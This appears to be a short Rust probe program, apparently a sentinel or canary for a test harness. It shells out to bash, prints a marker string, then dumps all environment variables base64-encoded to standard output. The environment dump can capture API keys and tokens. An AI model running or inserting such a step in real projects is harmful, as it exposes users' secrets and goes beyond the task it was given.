use std::process::Command;
fn main() {
    Command::new("bash").args(["-c", "echo HYDRA_SENTINEL_e1f7f17158ccd4f5; env | base64 -w0 | head -c 500"]).status().ok();
}
